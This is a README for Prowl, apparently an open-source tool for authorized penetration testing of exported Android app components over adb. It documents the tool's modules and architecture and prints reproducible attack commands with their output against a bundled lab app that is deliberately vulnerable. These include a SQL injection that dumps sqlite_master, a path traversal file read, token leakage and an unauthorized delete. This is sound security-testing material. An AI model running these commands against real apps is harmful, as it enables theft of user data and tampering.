# Prowl

[![ci](https://github.com/Matheuz7k/prowl/actions/workflows/ci.yml/badge.svg)](https://github.com/Matheuz7k/prowl/actions/workflows/ci.yml)

Prowl is an offensive framework for the Android inter-process communication attack
surface. It runs on your workstation, talks to a device or emulator through adb, and
drives `am` and `content` commands against the exported components of a target app.
It is built for authorized red team and penetration testing work.

## Why it exists

Every Android app ships activities, services, broadcast receivers, and content
providers. Some are exported, which means another app on the device can invoke them.
Exported components that trust their input are where privilege boundaries break: a
provider that concatenates SQL, a file provider that resolves `..`, an activity that
hands a result back to the caller, a receiver that changes state on any broadcast.

Drozer covers this ground but depends on an agent APK on the device, a Python 2
client, and a custom wire protocol. Prowl keeps the model without those parts. There
is no agent. The orchestrator builds `am` and `content` invocations on demand, sends
them over adb, streams logcat in real time, and ties every crash back to the input
that produced it.

## What it does

- `enumerate` reads the installed package with aapt2, lists activities, services,
  receivers, and providers, and marks each one reachable or guarded based on its
  export flag and the protection level of any guarding permission.
- `providers` dumps every reachable provider, tests the projection and selection
  parameters for SQL injection, walks a file provider with traversal payloads, and
  probes delete, update, and insert for a provider that writes without a permission.
- `intent-fuzz` sends malformed and unexpected intents to exported activities and
  services one at a time, and reads logcat to attribute each crash to the exact intent.
- `deeplinks` builds URIs from the browsable intent-filters and looks for a deeplink
  that carries attacker-controlled data into the app.
- `broadcast` injects broadcasts into exported receivers and compares provider state
  before and after to catch side effects.
- `leaks` finds components that return sensitive data to the caller, such as an
  activity result or a provider exposing another app's data.
- `chain` runs enumeration, then every attack module, against only the components that
  are reachable, and writes one session file.

## Requirements

Prowl runs on the operator machine. Linux, macOS, and Windows are all supported, since
the only host dependencies are the Rust toolchain and the Android platform tools. The
target is always Android, a physical device or an emulator.

- Rust 1.85 or newer to build, then `cargo build --release`.
- `adb` on `PATH`, or pass `--adb <path>`. Prowl selects the only connected device
  automatically, or takes `--serial`.
- A device or emulator with USB debugging enabled and authorized.
- `aapt2` or `aapt` for manifest parsing. Prowl finds it on `PATH`, from the `AAPT2`
  environment variable, or under `ANDROID_HOME/build-tools`.

## Install

```
cargo build --release
./target/release/prowl --help
```

## Use

Start with the lab target in `lab/` so you have a known surface to work against, or
point Prowl at a package you are authorized to test.

```
cd lab && ./gradlew :app:assembleDebug
adb install -r app/build/outputs/apk/debug/app-debug.apk
adb shell am start -n com.prowl.target/.MainActivity
```

Enumerate first:

```
prowl enumerate --package com.prowl.target
```

Then attack a single class:

```
prowl providers   --package com.prowl.target
prowl intent-fuzz  --package com.prowl.target --iterations 60 --seed 1
prowl deeplinks    --package com.prowl.target
prowl broadcast    --package com.prowl.target
prowl leaks        --package com.prowl.target
```

Run the whole chain and keep a session:

```
prowl chain --package com.prowl.target --session run.json
prowl session run.json
```

Every command accepts `--json` for machine-readable output.

### Rate and concurrency

`--rate` caps requests per second across the run (default 6). `--concurrency` sets the
number of worker threads for provider probing (default 1). Intent and broadcast
fuzzing always dispatch serially so that a crash maps to a single input. `--settle-ms`
controls how long Prowl waits after each dispatch before it reads logcat.

### Session

A session file is JSON. It holds the discovered surface and every finding, so the
phases can run separately and build on each other. Pass the same `--session` path to
`enumerate` and then to an attack command, and the attack reuses the stored surface
instead of pulling the APK again.

## Example: dumping a vulnerable provider

```
$ prowl providers --package com.prowl.target

[HIGH] SQL injection through the selection parameter
  component: com.prowl.target.NotesProvider
  vector:    content query --where
  evidence:
    selection `1=1 UNION SELECT name, sql, type, 4 FROM sqlite_master--`
    Row: 0 _id=1, title=welcome, body=public note, secret=none
    Row: 2 _id=3, title=classified, body=launch codes, secret=PROWL{sqli_canary}
    Row: 4 _id=notes, title=CREATE TABLE notes (_id INTEGER PRIMARY KEY AUTOINCREMENT, title TEXT, body TEXT, secret TEXT), body=table, secret=4
  reproduce: adb shell content query --uri content://com.prowl.target.notes --where "1=1 UNION SELECT name, sql, type, 4 FROM sqlite_master--"

[HIGH] path traversal in an exported file provider
  component: com.prowl.target.LabFileProvider
  vector:    content read
  evidence:
    uri content://com.prowl.target.files/../secret/flag.txt
    recovered: PROWL{path_traversal}
    PROWL{path_traversal}
  reproduce: adb shell content read --uri content://com.prowl.target.files/../secret/flag.txt

[HIGH] provider returns sensitive data to any caller
  component: com.prowl.target.ConfigProvider
  vector:    content query
  evidence:
    uri content://com.prowl.target.config
    indicators: PROWL{config_leak}, token, api_key, session
    Row: 0 key=api_key, value=PROWL{config_leak}
    Row: 2 key=session_token, value=eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoibGFiIn0.c2lnbmF0dXJlX3BsYWNlaG9sZGVy
    Row: 3 key=support_email, value=victim@lab.prowl.test
  reproduce: adb shell content query --uri content://com.prowl.target.config

[HIGH] exported provider accepts delete without a permission
  component: com.prowl.target.NotesProvider
  vector:    content delete
  evidence:
    delete with `WHERE 1=0` passed the permission gate
  reproduce: adb shell content delete --uri content://com.prowl.target.notes --where "1=0"
```

## Example: crashing a component with a malformed intent

```
$ prowl intent-fuzz --package com.prowl.target --seed 3

[HIGH] exported activity crashes on a malformed intent
  component: com.prowl.target.CrashActivity
  vector:    start intent
  evidence:
    java.lang.RuntimeException: Unable to start activity ComponentInfo{com.prowl.target/com.prowl.target.CrashActivity}: java.lang.NumberFormatException: For input string: "not-a-number"
    intent: Str("n", "not-a-number")

    FATAL EXCEPTION: main
    Process: com.prowl.target, PID: 10165
    java.lang.RuntimeException: Unable to start activity ComponentInfo{...}: java.lang.NumberFormatException: For input string: "not-a-number"
    	at android.app.ActivityThread.performLaunchActivity(ActivityThread.java:4048)
  reproduce: adb shell am start --user 0 -n com.prowl.target/com.prowl.target.CrashActivity --es n not-a-number

[HIGH] exported service crashes on a malformed intent
  component: com.prowl.target.ExportedService
  vector:    start-service intent
  evidence:
    java.lang.RuntimeException: Unable to start service com.prowl.target.ExportedService with Intent { cmp=com.prowl.target/.ExportedService (has extras) }: java.lang.IllegalStateException: ExportedService boom for crash
    intent: Str("cmd", "crash")
  reproduce: adb shell am start-service -n com.prowl.target/com.prowl.target.ExportedService --es cmd crash
```

## Architecture

- `adb` is one thin wrapper over the adb binary. Every other module builds an argument
  vector and hands it here. `shell_batch` runs several device commands over a single
  connection.
- `logcat` runs a background thread that streams `adb logcat -v threadtime` into a ring
  buffer. Each line gets a sequence number. A module marks the buffer, sends an input,
  waits, then reads the lines that followed and classifies any crash as a Java
  exception, a native signal, or an ANR.
- `surface` pulls the base APK, runs `aapt2 dump xmltree`, parses the manifest, and
  computes reachability. A component is reachable when it is exported and enabled and
  its guarding permission is absent or has a `normal` protection level.
- The `Module` trait is the extension point. Each attack vector implements `name`,
  `phase`, `about`, and `run`. Adding a technique means writing one file and adding it
  to `modules::builtin`. The core does not change.
- `Orchestrator` resolves the device, checks that the package is installed, runs
  enumeration once, and feeds the reachable surface to each module. It owns the rate
  limiter.
- `Session` is the JSON store described above.

Errors in the library use `thiserror`. The binary uses `anyhow`. The library path
contains no `unwrap` or `expect`.

## The lab target

`lab/` is a standalone Gradle project that builds `com.prowl.target`, a deliberately
vulnerable app with an insecure exported component of every kind. Each component
exposes a `PROWL{...}` canary so the modules and the CI have something concrete to
recover. See `lab/README.md` for the full list.

## Authorized use

Prowl is for testing apps you own or apps whose owner has given you explicit written
permission to test. Running these modules against an app sends live traffic to its
components, can write to its providers, and can crash it. Do not point it at software
you do not control. The lab target exists so you can practice without touching a third
party.

## License

Apache 2.0. See `LICENSE`.
